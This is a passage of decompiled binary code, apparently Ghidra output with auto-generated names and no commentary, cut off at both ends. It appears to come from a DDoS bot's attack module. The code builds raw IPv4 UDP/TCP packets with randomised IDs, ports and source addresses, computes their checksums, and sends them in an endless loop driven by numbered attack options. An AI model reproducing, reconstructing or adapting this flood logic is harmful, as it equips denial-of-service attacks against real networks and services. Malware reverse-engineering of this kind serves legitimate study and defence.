            DAT_00086874 = uVar39 ^ DAT_00086874;
          }
          uVar5 = FUN_0005d1a8(uVar43 & 0xffff);
          *(undefined2 *)(puVar10 + 0x14) = uVar5;
          uVar43 = local_60;
          if (local_60 == 0) {
            uVar33 = DAT_00086878 ^ DAT_00086868;
            uVar39 = DAT_0008687c ^ DAT_0008686c;
            DAT_00086878 = uVar33 ^ DAT_00086870 << 0x11;
            uVar37 = DAT_00086870 ^ DAT_00086880;
            uVar43 = DAT_00086880 + DAT_00086868 + 1;
            uVar11 = DAT_00086874 ^ DAT_00086884;
            DAT_0008686c = uVar11 ^ DAT_0008686c;
            DAT_00086880 = uVar11 << 0xd | uVar37 >> 0x13;
            DAT_00086884 = uVar37 << 0xd | uVar11 >> 0x13;
            DAT_0008687c = uVar39 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            DAT_00086868 = uVar37 ^ DAT_00086868;
            DAT_00086870 = uVar33 ^ DAT_00086870;
            DAT_00086874 = uVar39 ^ DAT_00086874;
          }
          uVar5 = FUN_0005d1a8(uVar43 & 0xffff);
          *(undefined2 *)(puVar10 + 0x16) = uVar5;
          uVar5 = FUN_0005d1a8(8);
          uVar41 = uVar41 + 1;
          iVar9 = *(int *)(param_1 + 0xc);
          *(undefined2 *)(puVar10 + 0x18) = uVar5;
          uVar43 = uVar41 & 0xff;
          uVar1 = DAT_00015548;
          uVar2 = DAT_00015540;
        } while ((int)uVar43 < iVar9);
      }
      do {
        if (0 < iVar9) {
          uVar43 = 0;
          uVar41 = 0;
          do {
            uVar27 = DAT_00086880;
            uVar34 = DAT_00086878;
            uVar39 = DAT_00086874;
            uVar11 = DAT_00086870;
            uVar37 = DAT_0008686c;
            uVar33 = DAT_00086868;
            puVar13 = *(undefined2 **)(iVar7 + uVar43 * 4);
            iVar9 = *(int *)(param_1 + 0x14);
            iVar29 = iVar9 + uVar43 * 0x18;
            local_44 = DAT_0008687c;
            local_40 = DAT_00086878;
            if (*(char *)(iVar29 + 4) == ' ') {
              local_5c = DAT_00086874;
              local_58 = DAT_0008686c;
              uVar30 = DAT_00086868;
              uVar26 = DAT_00086880;
              uVar38 = DAT_00086884;
            }
            else {
              local_58 = DAT_00086874 ^ DAT_00086884;
              local_5c = DAT_0008687c ^ DAT_0008686c;
              uVar30 = DAT_00086870 ^ DAT_00086880;
              local_44 = local_5c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
              uVar26 = local_58 << 0xd | uVar30 >> 0x13;
              uVar38 = uVar30 << 0xd | local_58 >> 0x13;
              bVar23 = 0x20 - *(char *)(iVar29 + 4);
              uVar35 = FUN_0005d1a0(-1 << (uint)bVar23);
              local_58 = local_58 ^ uVar37;
              uVar30 = uVar30 ^ uVar33;
              local_40 = uVar34 ^ uVar33 ^ uVar11 << 0x11;
              uVar11 = uVar34 ^ uVar33 ^ uVar11;
              local_5c = local_5c ^ uVar39;
              uVar37 = *(uint *)(iVar29 + 0xc);
              DAT_00086868 = uVar30;
              DAT_0008686c = local_58;
              DAT_00086870 = uVar11;
              DAT_00086874 = local_5c;
              DAT_00086878 = local_40;
              DAT_0008687c = local_44;
              DAT_00086880 = uVar26;
              DAT_00086884 = uVar38;
              uVar33 = FUN_0005d1a0(uVar27 + uVar33 & ~(-1 << (uint)bVar23));
              uVar33 = uVar33 | uVar37 & uVar35;
              *(uint *)(iVar29 + 0xc) = uVar33;
              *(uint *)(iVar9 + uVar43 * 0x18) = uVar33;
            }
            puVar44 = puVar13 + 10;
            if (local_68 == 0) {
              uVar6 = FUN_0005d1a8(uVar26 + uVar30 + 1 & 0xffff);
              uVar39 = local_5c ^ uVar38;
              *puVar44 = uVar6;
              uVar37 = local_44 ^ local_58;
              local_44 = uVar37 ^ (local_5c << 0x11 | uVar11 >> 0xf);
              uVar33 = uVar11 ^ uVar26;
              local_58 = uVar39 ^ local_58;
              local_5c = uVar37 ^ local_5c;
              uVar38 = uVar33 << 0xd | uVar39 >> 0x13;
              uVar26 = uVar39 << 0xd | uVar33 >> 0x13;
              uVar37 = local_40 ^ uVar30;
              local_40 = uVar37 ^ uVar11 << 0x11;
              uVar11 = uVar37 ^ uVar11;
              uVar30 = uVar33 ^ uVar30;
            }
            if (local_60 == 0) {
              uVar3 = FUN_0005d1a8(uVar26 + uVar30 + 1 & 0xffff);
              uVar39 = local_5c ^ uVar38;
              puVar13[0xb] = uVar3;
              uVar37 = local_44 ^ local_58;
              local_44 = uVar37 ^ (local_5c << 0x11 | uVar11 >> 0xf);
              uVar33 = uVar11 ^ uVar26;
              local_58 = uVar39 ^ local_58;
              local_5c = uVar37 ^ local_5c;
              uVar38 = uVar33 << 0xd | uVar39 >> 0x13;
              uVar26 = uVar39 << 0xd | uVar33 >> 0x13;
              uVar37 = local_40 ^ uVar30;
              local_40 = uVar37 ^ uVar11 << 0x11;
              uVar11 = uVar37 ^ uVar11;
              uVar30 = uVar33 ^ uVar30;
            }
            uVar33 = uVar38 + local_58 + (uint)CARRY4(uVar26,uVar30);
            uVar3 = FUN_0005d1a8((uVar26 + uVar30 + uVar33 + (uint)CARRY4(uVar26 + uVar30,uVar33)) %
                                 0xffff);
            uVar26 = uVar11 ^ uVar26;
            puVar13[2] = uVar3;
            uVar33 = uVar26 ^ uVar30;
            uVar28 = 0x80;
            if ((uVar33 + (uVar26 >> 0x13) & 1) == 0) {
              uVar28 = 0x40;
            }
            *(undefined1 *)(puVar13 + 4) = uVar28;
            uVar45 = local_40 ^ uVar30 ^ uVar11 << 0x11 ^ uVar33;
            uVar38 = local_5c ^ uVar38;
            uVar34 = local_44 ^ local_58 ^ local_5c;
            uVar37 = local_44 ^ local_58 ^ (local_5c << 0x11 | uVar11 >> 0xf) ^ uVar38 ^ local_58;
            uVar11 = local_40 ^ uVar30 ^ uVar11;
            uVar39 = uVar37 ^ uVar34;
            uVar30 = uVar45 ^ uVar11;
            uVar35 = uVar34 ^ (uVar26 << 0xd | uVar38 >> 0x13);
            uVar27 = uVar11 ^ (uVar38 << 0xd | uVar26 >> 0x13);
            uVar42 = uVar35 ^ uVar38 ^ local_58;
            uVar37 = uVar37 ^ (uVar34 << 0x11 | uVar11 >> 0xf) ^ uVar42;
            uVar34 = uVar37 ^ (uVar39 << 0x11 | uVar30 >> 0xf);
            uVar26 = uVar39 ^ (uVar27 << 0xd | uVar35 >> 0x13);
            uVar38 = uVar30 ^ (uVar35 << 0xd | uVar27 >> 0x13);
            uVar37 = uVar37 ^ uVar39;
            uVar33 = uVar27 ^ uVar33;
            uVar39 = uVar38 << 0xd | uVar26 >> 0x13;
            uVar11 = uVar45 ^ uVar11 << 0x11 ^ uVar33;
            uVar45 = uVar11 ^ uVar30;
            uVar35 = uVar26 << 0xd | uVar38 >> 0x13;
            uVar38 = uVar38 ^ uVar33;
            uVar26 = uVar26 ^ uVar42;
            uVar11 = uVar11 ^ uVar30 << 0x11 ^ uVar38;
            uVar30 = uVar45 ^ uVar35;
            if ((uVar33 + (uVar27 >> 0x13) & 1) == 0) {
              DAT_00086878 = uVar11 ^ uVar45 << 0x11;
              DAT_00086868 = uVar30 ^ uVar38;
              DAT_00086870 = uVar11 ^ uVar45;
              uVar34 = uVar34 ^ uVar26;
              DAT_0008687c = uVar34 ^ (uVar37 << 0x11 | uVar45 >> 0xf);
              uVar11 = uVar37 ^ uVar39;
              DAT_00086884 = uVar30 << 0xd | uVar11 >> 0x13;
              DAT_0008686c = uVar11 ^ uVar26;
              DAT_00086880 = uVar11 << 0xd | uVar30 >> 0x13;
              DAT_00086874 = uVar34 ^ uVar37;
              *(undefined8 *)((int)puVar13 + 0x1d) = uVar2;
              *(undefined8 *)((int)puVar13 + 0x25) = uVar1;
              *(undefined1 *)(puVar13 + 0xe) = 5;
              uVar11 = uVar39 + uVar26 + (uint)CARRY4(uVar35,uVar38);
              uVar33 = uVar35 + uVar38 >> 1 | uVar11 * -0x80000000;
              uVar11 = uVar11 >> 1;
              uVar11 = uVar33 + uVar11 + (uint)CARRY4(uVar33,uVar11);
              uVar40 = 0x1b;
              uVar28 = 0;
              cVar31 = ((byte)(uVar35 + uVar38) & 1 |
                       ((char)uVar11 -
                       (((byte)((ulonglong)uVar11 * 0xaaaaaaab >> 0x20) & 0xfe) + (char)(uVar11 / 3)
                       )) * '\x02') + 6;
              uVar12 = 0x2f;
            }
            else {
              uVar33 = FUN_0005d1a0(*(undefined4 *)(iVar9 + uVar43 * 0x18));
              uVar34 = uVar34 ^ uVar26;
              DAT_00086874 = uVar34 ^ uVar37;
              uVar27 = uVar37 ^ uVar39;
              DAT_00086870 = uVar11 ^ uVar45;
              DAT_00086884 = uVar30 << 0xd | uVar27 >> 0x13;
              DAT_00086880 = uVar27 << 0xd | uVar30 >> 0x13;
              DAT_0008687c = uVar34 ^ (uVar37 << 0x11 | uVar45 >> 0xf);
              DAT_00086868 = uVar30 ^ uVar38;
              DAT_00086878 = uVar11 ^ uVar45 << 0x11;
              DAT_0008686c = uVar27 ^ uVar26;
              puVar13[0x1a] = 0x578;
              *(char *)((int)puVar13 + 0x33) = (char)local_60;
              *(char *)(puVar13 + 0x19) = (char)(local_60 >> 8);
              uVar40 = 0x2a;
              *(uint *)(puVar13 + 0x1b) = uVar35 + uVar38;
              *(byte *)(puVar13 + 0x18) = ~(byte)(uVar33 >> 8);
              *(uint *)(puVar13 + 0x1d) = uVar39 + uVar26 + (uint)CARRY4(uVar35,uVar38);
              *(undefined8 *)((int)puVar13 + 0x1d) = uVar2;
              *(undefined8 *)((int)puVar13 + 0x25) = uVar1;
              cVar31 = '\x04';
              *(undefined1 *)(puVar13 + 0xe) = 7;
              uVar28 = (undefined1)(~uVar33 >> 0x18);
              *(byte *)((int)puVar13 + 0x2f) = ~(byte)(uVar33 >> 0x10);
              uVar12 = 0x3e;
              *(char *)((int)puVar13 + 0x31) = (char)~uVar33;
            }
            uVar12 = FUN_0005d1a8(uVar12);
            puVar13[1] = (short)uVar12;
            iVar9 = FUN_0005d1a8(uVar40);
            puVar13[0xc] = (short)iVar9;
            *(undefined1 *)(puVar13 + 0x17) = uVar28;
            *(char *)((int)puVar13 + 0x2d) = cVar31;
            puVar13[5] = 0;
            iVar29 = FUN_0005d280(*puVar13);
            iVar14 = FUN_0005d280(puVar13[1]);
            iVar15 = FUN_0005d280(puVar13[2]);
            iVar16 = FUN_0005d280(puVar13[3]);
            iVar17 = FUN_0005d280(puVar13[4]);
            iVar18 = FUN_0005d280(puVar13[5]);
            iVar19 = FUN_0005d280(puVar13[6]);
            iVar20 = FUN_0005d280(puVar13[7]);
            iVar21 = FUN_0005d280(puVar13[8]);
            iVar22 = FUN_0005d280(puVar13[9]);
            uVar11 = iVar29 + iVar14 + iVar15 + iVar16 + iVar17 + iVar18 + iVar19 + iVar20 + iVar21
                     + iVar22;
            if (0xffff < uVar11) {
              do {
                uVar11 = (uVar11 >> 0x10) + (uVar11 & 0xffff);
              } while (uVar11 >> 0x10 != 0);
            }
            iVar29 = 0;
            puVar13[5] = ~(ushort)uVar11;
            puVar13[0xd] = 0;
            uVar11 = FUN_0005d280(iVar9);
            uVar37 = *(uint *)(puVar13 + 6);
            uVar33 = *(uint *)(puVar13 + 8);
            if (1 < uVar11) {
              uVar39 = uVar11 - 3;
              iVar29 = 0;
              if (uVar11 < 3) {
                uVar39 = 0;
              }
              uVar34 = uVar11;
              puVar36 = puVar44;
              if (4 < uVar39) {
                auVar47 = ZEXT816(0);
                uVar30 = (uVar39 + 1 >> 1) + 1;
                uVar27 = uVar30 & 0x1fffc;
                uVar11 = uVar11 + uVar27 * -2;
                uVar39 = uVar27;
                do {
                  uVar48 = *(undefined8 *)puVar36;
                  puVar36 = puVar36 + 4;
                  uVar39 = uVar39 - 4;
                  auVar47 = VectorAdd(auVar47,uVar48,2,1);
                } while (uVar39 != 0);
                uVar48 = VectorAdd(auVar47._0_8_,auVar47._8_8_,4);
                puVar44 = puVar44 + uVar27;
                iVar29 = (int)uVar48 + (int)((ulonglong)uVar48 >> 0x20);
                uVar34 = uVar11;
                puVar36 = puVar44;
                if (uVar30 == uVar27) goto LAB_000445f4;
              }
              do {
                puVar44 = puVar36 + 1;
                iVar29 = iVar29 + (uint)*puVar36;
                uVar11 = uVar34 - 2;
                bVar46 = 3 < uVar34;
                uVar34 = uVar11;
                puVar36 = puVar44;
              } while (bVar46);
            }
LAB_000445f4:
            bVar46 = uVar11 == 1;
            if (bVar46) {
              uVar11 = (uint)(byte)*puVar44;
            }
            if (bVar46) {
              iVar29 = iVar29 + uVar11;
            }
            iVar14 = FUN_0005d1a8(*(undefined1 *)((int)puVar13 + 9));
            uVar11 = iVar9 + (uVar37 >> 0x10) + (uVar37 & 0xffff) + (uVar33 >> 0x10) +
                     (uVar33 & 0xffff) + iVar29 + iVar14;
            if (0xffff < uVar11) {
              do {
                uVar11 = (uVar11 >> 0x10) + (uVar11 & 0xffff);
              } while (uVar11 >> 0x10 != 0);
            }
            iVar9 = *(int *)(param_1 + 0x14);
            puVar13[0xd] = ~(ushort)uVar11;
            iVar9 = iVar9 + uVar43 * 0x18;
            *(undefined2 *)(iVar9 + 10) = puVar13[0xb];
            uVar12 = FUN_0005d280(uVar12);
            FUN_0005d31c(iVar8,puVar13,uVar12,0x4000,iVar9 + 8,0x10);
            iVar9 = *(int *)(param_1 + 0xc);
            uVar41 = uVar41 + 1;
            uVar43 = uVar41 & 0xff;
          } while ((int)uVar43 < iVar9);
        }
        if (iVar24 != 0) {
          FUN_000630b0();
          iVar9 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00062d9c(iVar8);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0004467c @ 0004467c
// ---------------------------------------------------------

void FUN_0004467c(int param_1)

{
  bool bVar1;
  char cVar2;
  ushort uVar3;
  undefined2 uVar4;
  int iVar5;
  int iVar6;
  undefined2 *puVar7;
  undefined4 uVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  char *pcVar26;
  uint uVar27;
  int extraout_r2;
  ushort *puVar28;
  byte bVar29;
  char *pcVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  uint *puVar34;
  uint uVar35;
  int iVar36;
  ushort *puVar37;
  uint uVar38;
  uint uVar39;
  int iVar40;
  uint uVar41;
  uint uVar42;
  bool bVar43;
  bool bVar44;
  bool bVar45;
  undefined1 auVar46 [16];
  undefined8 uVar47;
  uint local_9c;
  int local_90;
  uint local_84;
  uint local_80;
  uint local_74;
  uint local_70;
  uint local_6c;
  uint local_3c;
  undefined4 local_38;
  uint local_34;
  int local_30;
  int local_2c;
  
  pcVar30 = *(char **)(param_1 + 0x18);
  local_34 = 0;
  if (pcVar30 == (char *)0x0) {
    local_90 = 0;
    uVar39 = 0x200;
    uVar33 = 0;
    iVar19 = 0;
    local_9c = 0;
    iVar20 = 0;
    local_80 = 0;
    local_84 = 0;
    local_3c = 0;
    bVar1 = false;
    goto LAB_00044a0c;
  }
  iVar19 = 0;
  local_80 = 0;
  local_84 = 0;
  pcVar26 = pcVar30;
  if (0 < *(int *)(param_1 + 0x10)) {
    do {
      if (*pcVar26 == '\0') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_84 = FUN_0005d280(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
          goto LAB_00044728;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
    local_84 = 0;
  }
LAB_00044728:
  if (0 < *(int *)(param_1 + 0x10)) {
    iVar19 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x01') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_80 = FUN_0005d280(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
          goto LAB_00044780;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
    local_80 = 0;
  }
LAB_00044780:
  uVar39 = 0x200;
  if (0 < *(int *)(param_1 + 0x10)) {
    iVar19 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x02') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          uVar39 = FUN_0005d280(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
  }
  iVar19 = 0;
  local_3c = 0;
  local_9c = 0;
  pcVar26 = pcVar30;
  if (0 < *(int *)(param_1 + 0x10)) {
    do {
      if (*pcVar26 == '\x03') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_9c = FUN_0005d280(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
          goto LAB_00044834;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
    local_9c = 0;
  }
LAB_00044834:
  if (0 < *(int *)(param_1 + 0x10)) {
    iVar19 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x04') {
        if (*(undefined2 **)(pcVar30 + iVar19 * 0xc + 4) != (undefined2 *)0x0) {
          local_3c = FUN_0005d280(**(undefined2 **)(pcVar30 + iVar19 * 0xc + 4));
          goto LAB_0004488c;
        }
        break;
      }
      iVar19 = iVar19 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar19);
    local_3c = 0;
  }
LAB_0004488c:
  iVar20 = 0;
  iVar19 = 0;
  bVar1 = false;
  pcVar26 = pcVar30;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_000448e4:
    iVar20 = *(int *)(param_1 + 0x10);
    if (0 < iVar20) goto LAB_00044910;
LAB_000448f0:
    iVar20 = *(int *)(param_1 + 0x10);
  }
  else {
    do {
      if (*pcVar26 == '\t') {
        if (*(undefined4 **)(pcVar30 + iVar20 * 0xc + 4) != (undefined4 *)0x0) {
          iVar19 = FUN_0005d278(**(undefined4 **)(pcVar30 + iVar20 * 0xc + 4));
          goto LAB_000448e4;
        }
        break;
      }
      iVar20 = iVar20 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar20);
    iVar19 = 0;
    iVar20 = *(int *)(param_1 + 0x10);
    if (iVar20 < 1) goto LAB_000448f0;
LAB_00044910:
    iVar21 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x05') {
        if (*(undefined4 **)(pcVar30 + iVar21 * 0xc + 4) != (undefined4 *)0x0) {
          cVar2 = FUN_0005d278(**(undefined4 **)(pcVar30 + iVar21 * 0xc + 4));
          bVar1 = cVar2 == '\0';
          goto LAB_00044964;
        }
        break;
      }
      iVar21 = iVar21 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (iVar20 != iVar21);
    bVar1 = false;
LAB_00044964:
    iVar20 = *(int *)(param_1 + 0x10);
  }
  if (0 < iVar20) {
    iVar21 = 0;
    pcVar26 = pcVar30;
    do {
      if (*pcVar26 == '\x06') {
        iVar20 = 0;
        local_90 = *(int *)(pcVar30 + iVar21 * 0xc + 4);
        uVar33 = *(uint *)(pcVar30 + iVar21 * 0xc + 8);
        if (bVar1) goto LAB_000449d8;
        goto LAB_00044a0c;
      }
      iVar21 = iVar21 + 1;
      pcVar26 = pcVar26 + 0xc;
    } while (iVar20 != iVar21);
  }
  local_90 = 0;
  uVar33 = 0;
  if (bVar1) {
LAB_000449d8:
    uVar22 = uVar33;
    if (local_90 == 0) {
      uVar22 = uVar39;
    }
    iVar20 = FUN_00039f44(uVar22 & 0xffff,local_9c,local_3c,local_90,&local_34);
  }
  else {
    iVar20 = 0;
    local_90 = 0;
  }
LAB_00044a0c:
  iVar21 = FUN_0005aa20(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar21 != 0) && (iVar5 = FUN_0005d44c(2,3,0x11), iVar5 != -1)) {
    local_38 = 1;
    iVar6 = FUN_0005d34c(iVar5,0,3,&local_38,4);
    if (iVar6 != -1) {
      iVar6 = *(int *)(param_1 + 0xc);
      if (0 < iVar6) {
        uVar22 = uVar33;
        if (local_90 == 0) {
          uVar22 = uVar39;
        }
        iVar36 = 0;
        iVar40 = 0;
        do {
          iVar6 = *(int *)(param_1 + 0x14);
          puVar7 = (undefined2 *)FUN_0005aa20(0x5e6,1);
          *(undefined2 **)(iVar21 + iVar40 * 4) = puVar7;
          FUN_00061140(puVar7 + 1,0,0x5e4);
          puVar7[4] = 0x1140;
          *puVar7 = 0x45;
          *(undefined4 *)(puVar7 + 8) = *(undefined4 *)(iVar6 + iVar36);
          uVar35 = DAT_00086870 ^ DAT_00086880;
          puVar7[2] = (short)DAT_00086880 + (short)DAT_00086868;
          uVar31 = DAT_00086874 ^ DAT_00086884;
          uVar27 = DAT_00086878 ^ DAT_00086868;
          DAT_00086878 = uVar27 ^ DAT_00086870 << 0x11;
          uVar41 = DAT_0008687c ^ DAT_0008686c;
          DAT_00086880 = uVar31 << 0xd | uVar35 >> 0x13;
          DAT_00086884 = uVar35 << 0xd | uVar31 >> 0x13;
          DAT_0008687c = uVar41 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
          DAT_00086868 = uVar35 ^ DAT_00086868;
          DAT_0008686c = uVar31 ^ DAT_0008686c;
          DAT_00086870 = uVar27 ^ DAT_00086870;
          DAT_00086874 = uVar41 ^ DAT_00086874;
          uVar8 = FUN_00051bac();
          *(undefined4 *)(puVar7 + 6) = uVar8;
          if (bVar1) {
            iVar20 = FUN_00039f44(uVar22 & 0xffff,local_9c,local_3c,local_90,&local_34);
            FUN_00036ed0(puVar7 + 0xe,iVar20,local_34);
          }
          iVar36 = iVar36 + 0x18;
          iVar40 = iVar40 + 1;
          iVar6 = *(int *)(param_1 + 0xc);
        } while (iVar40 < iVar6);
      }
      if (local_90 == 0) {
        uVar33 = uVar39;
      }
      uVar33 = uVar33 & 0xffff;
      uVar39 = local_9c;
      if (local_3c == 0) {
        uVar39 = uVar33;
      }
      if (local_9c == 0) {
        uVar39 = uVar33;
      }
      bVar43 = local_3c < local_9c;
      uVar22 = local_3c - local_9c;
      bVar44 = local_9c < local_3c;
      do {
        if (0 < iVar6) {
          iVar36 = 0;
          do {
            iVar6 = *(int *)(param_1 + 0x14);
            puVar7 = *(undefined2 **)(iVar21 + iVar36 * 4);
            if (!bVar1) {
              if (local_90 == 0) {
                uVar27 = uVar39;
                if (local_9c != 0 && bVar44) {
                  uVar31 = DAT_00086878 ^ DAT_00086868;
                  DAT_00086878 = uVar31 ^ DAT_00086870 << 0x11;
                  uVar27 = DAT_00086870 ^ DAT_00086880;
                  uVar41 = DAT_0008687c ^ DAT_0008686c;
                  uVar35 = DAT_00086874 ^ DAT_00086884;
                  DAT_0008687c = uVar41 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                  bVar45 = CARRY4(DAT_00086880,DAT_00086868);
                  iVar40 = DAT_00086880 + DAT_00086868;
                  iVar20 = DAT_00086884 + DAT_0008686c;
                  DAT_00086884 = uVar27 << 0xd | uVar35 >> 0x13;
                  DAT_00086868 = uVar27 ^ DAT_00086868;
                  DAT_0008686c = uVar35 ^ DAT_0008686c;
                  DAT_00086870 = uVar31 ^ DAT_00086870;
                  DAT_00086874 = uVar41 ^ DAT_00086874;
                  DAT_00086880 = uVar35 << 0xd | uVar27 >> 0x13;
                  FUN_00037430(iVar40,iVar20 + (uint)bVar45,uVar22 + 1,
                               (uint)(0xfffffffe < uVar22) - (uint)bVar43);
                  uVar27 = extraout_r2 + local_9c;
                }
                local_34 = uVar27;
                iVar20 = thunk_FUN_0005b8cc(uVar27);
                if (iVar20 == 0) {
                  iVar20 = 0;
                }
                else {
                  uVar35 = 0;
                  uVar31 = DAT_00086868;
                  if (uVar27 < 8) {
                    if (uVar27 != 0) {
LAB_00044ee0:
                      uVar31 = DAT_00086878 ^ DAT_00086868;
                      DAT_00086878 = uVar31 ^ DAT_00086870 << 0x11;
                      uVar38 = DAT_0008687c ^ DAT_0008686c;
                      uVar41 = DAT_00086870 ^ DAT_00086880;
                      uVar32 = DAT_00086874 ^ DAT_00086884;
                      DAT_0008687c = uVar38 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                      local_30 = DAT_00086880 + DAT_00086868;
                      local_2c = DAT_00086884 + DAT_0008686c +
                                 (uint)CARRY4(DAT_00086880,DAT_00086868);
                      DAT_00086868 = uVar41 ^ DAT_00086868;
                      DAT_0008686c = uVar32 ^ DAT_0008686c;
                      DAT_00086870 = uVar31 ^ DAT_00086870;
                      DAT_00086874 = uVar38 ^ DAT_00086874;
                      DAT_00086880 = uVar32 << 0xd | uVar41 >> 0x13;
                      DAT_00086884 = uVar41 << 0xd | uVar32 >> 0x13;
                      FUN_00036ed0(iVar20 + uVar35,&local_30,uVar27 - uVar35);
                    }
                  }
                  else {
                    do {
                      *(int *)(iVar20 + uVar35) = DAT_00086880 + uVar31;
                      uVar38 = DAT_0008687c ^ DAT_0008686c;
                      ((int *)(iVar20 + uVar35))[1] =
                           DAT_00086884 + DAT_0008686c + (uint)CARRY4(DAT_00086880,uVar31);
                      uVar32 = DAT_00086874 ^ DAT_00086884;
                      DAT_0008687c = uVar38 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
                      uVar41 = DAT_00086870 ^ DAT_00086880;
                      DAT_00086868 = uVar41 ^ uVar31;
                      DAT_00086874 = uVar38 ^ DAT_00086874;
                      DAT_00086884 = uVar41 << 0xd | uVar32 >> 0x13;
                      DAT_0008686c = uVar32 ^ DAT_0008686c;
                      DAT_00086880 = uVar32 << 0xd | uVar41 >> 0x13;
                      uVar31 = DAT_00086878 ^ uVar31;
                      DAT_00086878 = uVar31 ^ DAT_00086870 << 0x11;
                      DAT_00086870 = uVar31 ^ DAT_00086870;
                      uVar41 = uVar35 + 0x10;
                      uVar35 = uVar35 + 8;
                      uVar31 = DAT_00086868;
                    } while (uVar41 <= uVar27);
                    if (uVar35 < uVar27) goto LAB_00044ee0;
                  }
                }
              }
              else {
                local_34 = uVar33;
                iVar20 = thunk_FUN_0005b8cc(uVar33);
                if (iVar20 == 0) {
                  iVar20 = 0;
                }
                else {
                  FUN_00036ed0(iVar20,local_90,uVar33);
                }
              }
              FUN_00036ed0(puVar7 + 0xe,iVar20,local_34);
            }
            puVar34 = (uint *)(iVar6 + iVar36 * 0x18);
            if ((char)puVar34[1] == ' ') {
              uVar23 = *puVar34;
              local_3c = DAT_00086878;
            }
            else {
              bVar29 = 0x20 - (char)puVar34[1];
              uVar25 = FUN_0005d1a0(-1 << (uint)bVar29);
              uVar9 = DAT_00086884;
              uVar42 = DAT_00086880;
              uVar32 = DAT_0008687c;
              uVar38 = DAT_00086878;
              uVar41 = DAT_00086874;
              uVar35 = DAT_00086870;
              uVar31 = DAT_0008686c;
              uVar27 = DAT_00086868;
              uVar24 = puVar34[3];
              uVar23 = FUN_0005d1a0(DAT_00086880 + DAT_00086868 & ~(-1 << (uint)bVar29));
              uVar42 = uVar35 ^ uVar42;
              uVar23 = uVar23 | uVar24 & uVar25;
              uVar9 = uVar41 ^ uVar9;
              puVar34[3] = uVar23;
              DAT_00086884 = uVar42 << 0xd | uVar9 >> 0x13;
              DAT_00086880 = uVar9 << 0xd | uVar42 >> 0x13;
              uVar32 = uVar32 ^ uVar31;
              *puVar34 = uVar23;
              DAT_0008687c = uVar32 ^ (uVar41 << 0x11 | uVar35 >> 0xf);
              DAT_0008686c = uVar9 ^ uVar31;
              DAT_00086868 = uVar42 ^ uVar27;
              uVar38 = uVar38 ^ uVar27;
              local_3c = uVar38 ^ uVar35 << 0x11;
              DAT_00086874 = uVar32 ^ uVar41;
              DAT_00086870 = uVar38 ^ uVar35;
            }
            uVar27 = local_34;
            local_6c = DAT_00086874 ^ DAT_00086884;
            *(uint *)(puVar7 + 8) = uVar23;
            puVar7[2] = (short)DAT_00086880 + (short)DAT_00086868;
            local_74 = DAT_00086870 ^ DAT_00086880;
            uVar41 = local_6c << 0xd | local_74 >> 0x13;
            uVar38 = local_74 << 0xd | local_6c >> 0x13;
            puVar37 = puVar7 + 10;
            uVar42 = DAT_0008687c ^ DAT_0008686c ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
            uVar32 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
            local_6c = local_6c ^ DAT_0008686c;
            local_74 = local_74 ^ DAT_00086868;
            local_70 = local_3c ^ DAT_00086868 ^ DAT_00086870 << 0x11;
            uVar35 = local_3c ^ DAT_00086868 ^ DAT_00086870;
            DAT_00086868 = local_74;
            DAT_0008686c = local_6c;
            DAT_00086870 = uVar35;
            DAT_00086874 = uVar32;
            DAT_00086878 = local_70;
            DAT_0008687c = uVar42;
            DAT_00086880 = uVar41;
            DAT_00086884 = uVar38;
            uVar8 = FUN_0005d1a8(local_34 + 0x1c & 0xffff);
            puVar7[1] = (short)uVar8;
            uVar31 = local_80;
            if (local_80 == 0) {
              uVar25 = uVar32 ^ uVar38;
              uVar9 = uVar35 ^ uVar41;
              DAT_00086880 = uVar25 << 0xd | uVar9 >> 0x13;
              uVar38 = uVar9 << 0xd | uVar25 >> 0x13;
